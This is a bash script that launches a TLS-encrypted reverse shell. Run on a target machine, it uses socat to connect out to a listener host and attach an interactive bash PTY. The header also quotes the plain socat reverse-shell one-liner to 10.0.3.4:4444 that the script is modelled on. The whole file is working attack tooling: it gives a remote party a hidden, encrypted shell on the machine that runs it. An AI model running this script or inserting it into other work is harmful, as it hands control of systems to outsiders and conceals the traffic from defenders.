#!/usr/bin/env bash
# Encrypted equivalent of ropnop method 2's reverse-shell launcher:
#   socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:10.0.3.4:4444
#
# Usage on the remote/target side:
#   ./connect-reverse-encrypted.sh LISTENER_HOST [PORT]
# or:
#   LISTENER_HOST=10.0.3.4 PORT=4444 ./connect-reverse-encrypted.sh
set -euo pipefail

SCRIPT_DIR="$(cd -- "$(dirname -- "${BASH_SOURCE[0]}")" && pwd)"
CERT_DIR="${CERT_DIR:-$SCRIPT_DIR/../certs}"
LISTENER_HOST="${1:-${LISTENER_HOST:-}}"
PORT="${2:-${PORT:-4444}}"
MIN_TLS="${MIN_TLS:-TLS1.2}"
CIPHERS="${CIPHERS:-HIGH:!aNULL:!eNULL:!MD5:!RC4:!3DES}"
SHELL_BIN="${SHELL_BIN:-bash}"
SOCAT_BIN="${SOCAT_BIN:-socat}"

if [[ "${1:-}" == "-h" || "${1:-}" == "--help" ]]; then
  cat <<'EOF'
Usage: connect-reverse-encrypted.sh LISTENER_HOST [PORT]
   or: LISTENER_HOST=HOST PORT=PORT connect-reverse-encrypted.sh

Connects outbound over mutually-authenticated TLS and spawns the interactive
PTY shell. Same role as method 2's `socat exec:'bash -li',pty,stderr,setsid,
sigint,sane tcp:10.0.3.4:4444`, but encrypted with TLS.

Environment: CERT_DIR, PORT (4444), LISTENER_HOST, REMOTE_TERM, SHELL_BIN,
             MIN_TLS (TLS1.2), CIPHERS, SOCAT_BIN, SOCAT_VERBOSE (0/1).
EOF
  exit 0
fi

if [[ -z "$LISTENER_HOST" ]]; then
  echo "Usage: $0 LISTENER_HOST [PORT]" >&2
  echo "   or: LISTENER_HOST=HOST PORT=PORT $0" >&2
  exit 2
fi
if [[ "$LISTENER_HOST" =~ [[:space:],] ]]; then
  echo "ERROR: LISTENER_HOST must not contain whitespace or commas" >&2
  exit 2
fi
if [[ ! "$PORT" =~ ^[0-9]+$ ]] || (( PORT < 1 || PORT > 65535 )); then
  echo "ERROR: PORT must be an integer from 1 to 65535" >&2
  exit 2
fi
if ! command -v "$SOCAT_BIN" >/dev/null 2>&1; then
  echo "ERROR: socat not found (set SOCAT_BIN)" >&2
  exit 127
fi
if [[ ! "$SHELL_BIN" =~ ^[A-Za-z0-9_./-]+$ ]]; then
  echo "ERROR: SHELL_BIN must be a plain executable name or path" >&2
  exit 2
fi

CA_CERT="$CERT_DIR/ca.crt"
CLIENT_CERT="$CERT_DIR/client.crt"
CLIENT_KEY="$CERT_DIR/client.key"
for required in "$CA_CERT" "$CLIENT_CERT" "$CLIENT_KEY"; do
  if [[ ! -r "$required" ]]; then
    echo "ERROR: missing or unreadable cert file: $required" >&2
    exit 1
  fi
done
for path in "$CA_CERT" "$CLIENT_CERT" "$CLIENT_KEY"; do
  if [[ "$path" == *,* ]]; then
    echo "ERROR: certificate paths must not contain commas: $path" >&2
    exit 2
  fi
done

# A reverse shell launched from a non-interactive context often inherits an
# empty or "dumb" TERM. Give the remote PTY a usable default in that case.
REMOTE_TERM="${REMOTE_TERM:-${TERM:-}}"
if [[ -z "$REMOTE_TERM" || "$REMOTE_TERM" == "dumb" ]]; then
  REMOTE_TERM="xterm-256color"
fi
if [[ "$REMOTE_TERM" == *,* || "$REMOTE_TERM" == *$'\n'* ]]; then
  echo "ERROR: REMOTE_TERM must not contain commas or newlines" >&2
  exit 2
fi

export TERM="$REMOTE_TERM"

# OPENSSL:<host>:<port> validates the server certificate against ca.crt and
# checks that it matches <host> (or its SAN) before any shell data is sent.
ADDRESS="OPENSSL:${LISTENER_HOST}:${PORT},cert=${CLIENT_CERT},key=${CLIENT_KEY},cafile=${CA_CERT},verify=1,min-version=${MIN_TLS},ciphers=${CIPHERS}"
if [[ "${SOCAT_VERBOSE:-0}" == "1" ]]; then
  exec "$SOCAT_BIN" -d -d "$ADDRESS" "exec:${SHELL_BIN} -li,pty,stderr,setsid,sigint,sane"
fi
exec "$SOCAT_BIN" "$ADDRESS" "exec:${SHELL_BIN} -li,pty,stderr,setsid,sigint,sane"
